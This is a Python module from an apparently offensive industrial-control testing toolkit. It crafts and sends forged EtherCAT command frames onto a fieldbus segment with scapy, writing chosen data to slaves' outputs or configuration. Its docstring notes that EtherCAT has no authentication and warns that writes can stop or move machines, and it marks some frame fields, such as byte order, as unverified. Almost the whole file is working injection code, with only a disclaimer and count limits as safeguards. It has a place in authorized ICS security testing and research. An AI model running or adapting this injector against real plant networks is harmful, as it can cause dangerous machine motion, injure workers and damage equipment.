"""EtherCAT frame injection: send forged EtherCAT command frames to an EtherCAT segment.

EtherCAT is a fieldbus that carries its process data directly in Ethernet frames. A master sends one frame
that travels through every slave on the segment; each slave reads or writes the datagrams addressed to it and
increments the working counter (WKC) it finds in each datagram. EtherCAT has no authentication: a slave acts
on any datagram it receives with a valid frame structure, so a host on the segment can inject frames that
write output data or configuration to slaves.

This module sends EtherCAT command frames from the operator's port. The operator chooses the command
(APRD to LRW, and so on), the index, the address and the data. The module does not read the replies and does
not know the slaves on the segment; it sends frames as built, and the effect is seen on the slaves.

Frame layout: Ethernet II, EtherType 0x88A4, then the EtherCAT frame header (16 bits: length, 11 bits; reserved,
1 bit; type, 4 bits; type 1 is an EtherCAT command), then one datagram: command (1), index (1), address (4), LRCM
(2: length, 11 bits; reserved, 3 bits; C bit; M bit), IRQ (2), data, WKC (2).

Verified from sources: EtherType 0x88A4; the frame header with an 11-bit length, a 1-bit reserved field and a
4-bit type, where type 1 is an EtherCAT command; the datagram header of 10 octets (command, index, address,
LRCM, IRQ) followed by the data and the 2-octet working counter; the frame length counting the datagrams and
not the EtherCAT header; the command codes NOP 0, APRD 1, APWR 2, APRW 3, FPRD 4, FPWR 5, FPRW 6, BRD 7, BWR 8,
BRW 9, LRD 10, LWR 11, LRW 12, ARMW 13 and FRMW 14; the address as a 16-bit auto-increment or configured station
address (ADP) and a 16-bit offset (ADO) for the position commands, and a 32-bit logical address for the LRD, LWR
and LRW commands.

NOT verified in the sources used: the byte order of the address and the length fields (the module writes them
little-endian), the reserved bit pattern of the LRCM field (the module writes 0 for C and M), and whether a
slave rejects a frame whose WKC is 0 (the module sends 0). The module marks them.

Intended only for networks you own or are explicitly authorized to test. Writes to slaves can stop or move
machines; run it only with the machine de-energized or behind a safety system.
"""

from __future__ import annotations

import struct
import threading
from collections.abc import Callable
from dataclasses import dataclass, replace
from typing import Any

from scapy.all import Ether, sendp
from scapy.packet import Packet, Raw

from macabre.attacks.common import Runner, normalize_unicast_mac, read_interface_mac, run_command

ETHERTYPE_ETHERCAT = 0x88A4
FRAME_TYPE_COMMAND = 0x1
MAX_FRAME_LENGTH = 0x07FF          # 11-bit length field
COMMANDS: dict[str, int] = {
    "APRD": 1, "APWR": 2, "APRW": 3,
    "FPRD": 4, "FPWR": 5, "FPRW": 6,
    "BRD": 7, "BWR": 8, "BRW": 9,
    "LRD": 10, "LWR": 11, "LRW": 12,
    "ARMW": 13, "FRMW": 14,
}
MAX_DATA_LENGTH = 1024             # operator limit; keeps the frame well under the Ethernet MTU
MAX_COUNT = 20
MIN_INTERVAL_SECONDS = 0.001
MAX_INTERVAL_SECONDS = 10.0


@dataclass(frozen=True)
class EthercatConfig:
    iface: str                          # operator interface, on the EtherCAT segment under test
    command: str = "LWR"                # one of COMMANDS
    index: int = 1                      # datagram index, 0 to 255; each frame uses the next value
    address: int = 0x00010000           # 32-bit logical address (LRD, LWR, LRW) or ADP:ADO (position commands)
    data: bytes = b"\x01\x02\x03\x04"   # 1 to MAX_DATA_LENGTH octets
    destination: str = "ff:ff:ff:ff:ff:ff"  # Ethernet destination; EtherCAT frames are usually broadcast
    source_mac: str = ""                # Ethernet source; empty = this interface's MAC
    count: int = 3                      # frames to send, 1 to 20
    interval: float = 0.5               # seconds between frames
    dry_run: bool = False               # build frames but do not send them

    def __post_init__(self) -> None:
        if self.command not in COMMANDS:
            raise ValueError(f"The command must be one of: {', '.join(COMMANDS)}.")
        if not 0 <= self.index <= 0xFF:
            raise ValueError("The index must be an 8-bit value.")
        if not 0 <= self.address <= 0xFFFFFFFF:
            raise ValueError("The address must be a 32-bit value.")
        if not 1 <= len(self.data) <= MAX_DATA_LENGTH:
            raise ValueError(f"The data must be between 1 and {MAX_DATA_LENGTH} octets.")
        if len(bytes.fromhex(self.destination.replace(":", ""))) != 6:
            raise ValueError("The destination must be a 6-octet MAC address.")
        if self.source_mac:
            normalize_unicast_mac(self.source_mac)
        if not 1 <= self.count <= MAX_COUNT:
            raise ValueError(f"The count must be between 1 and {MAX_COUNT}.")
        if not MIN_INTERVAL_SECONDS <= self.interval <= MAX_INTERVAL_SECONDS:
            raise ValueError(
                f"The interval must be between {MIN_INTERVAL_SECONDS:g} and {MAX_INTERVAL_SECONDS:g} seconds."
            )


@dataclass
class EthercatStats:
    frames: int = 0
    source_mac: str = ""
    status: str = ""


def build_ethercat_pdu(command: int, index: int, address: int, data: bytes) -> bytes:
    """EtherCAT frame header and one datagram (no FCS). Length counts the datagram, not the header.

    C and M are 0 (not circulated, last datagram). The byte order of the address and the length is NOT verified;
    the module writes little-endian.
    """
    lrcm = len(data) & MAX_FRAME_LENGTH  # length 11 bits; R, C and M left at 0
    datagram = struct.pack("<BBIHH", command, index, address, lrcm, 0) + data + struct.pack("<H", 0)  # IRQ, WKC
    header = struct.pack("<H", (len(datagram) & MAX_FRAME_LENGTH) | (FRAME_TYPE_COMMAND << 12))
    return header + datagram


def build_ethercat_frame(source_mac: str, destination: str, command: str, index: int, address: int,
                         data: bytes) -> Packet:
    """Ethernet II frame with EtherType 0x88A4 and one EtherCAT command datagram."""
    return Ether(src=normalize_unicast_mac(source_mac), dst=destination, type=ETHERTYPE_ETHERCAT) / Raw(
        load=build_ethercat_pdu(COMMANDS[command], index, address, data)
    )


def run_ethercat_injection(
    config: EthercatConfig,
    stop_event: threading.Event,
    on_progress: Callable[[EthercatStats], None],
    run: Runner | None = None,
    send: Callable[..., Any] | None = None,
) -> EthercatStats:
    """Send `count` EtherCAT command frames, one per interval, unless `stop_event` is set."""
    run = run or run_command
    send = send or sendp
    mac = normalize_unicast_mac(config.source_mac) if config.source_mac else read_interface_mac(config.iface, run)
    summary = (
        f"{config.count} {config.command} frame(s) to {config.destination}, address 0x{config.address:08x}, "
        f"{len(config.data)} data octet(s)"
    )

    if config.dry_run:
        stats = EthercatStats(source_mac=mac, status=f"Dry run: would send {summary}. Nothing sent.")
        on_progress(replace(stats))
        return stats

    stats = EthercatStats(source_mac=mac)
    while not stop_event.is_set() and stats.frames < config.count:
        index = (config.index + stats.frames) & 0xFF
        send(
            build_ethercat_frame(mac, config.destination, config.command, index, config.address, config.data),
            iface=config.iface,
            verbose=False,
        )
        stats.frames += 1
        on_progress(replace(stats))
        stop_event.wait(config.interval)
    stats.status = (
        f"Sent {stats.frames} of {config.count} requested EtherCAT frame(s) ({summary}). Check the slaves' "
        "process data and states; this module does not read the replies."
    )
    on_progress(replace(stats))
    return stats
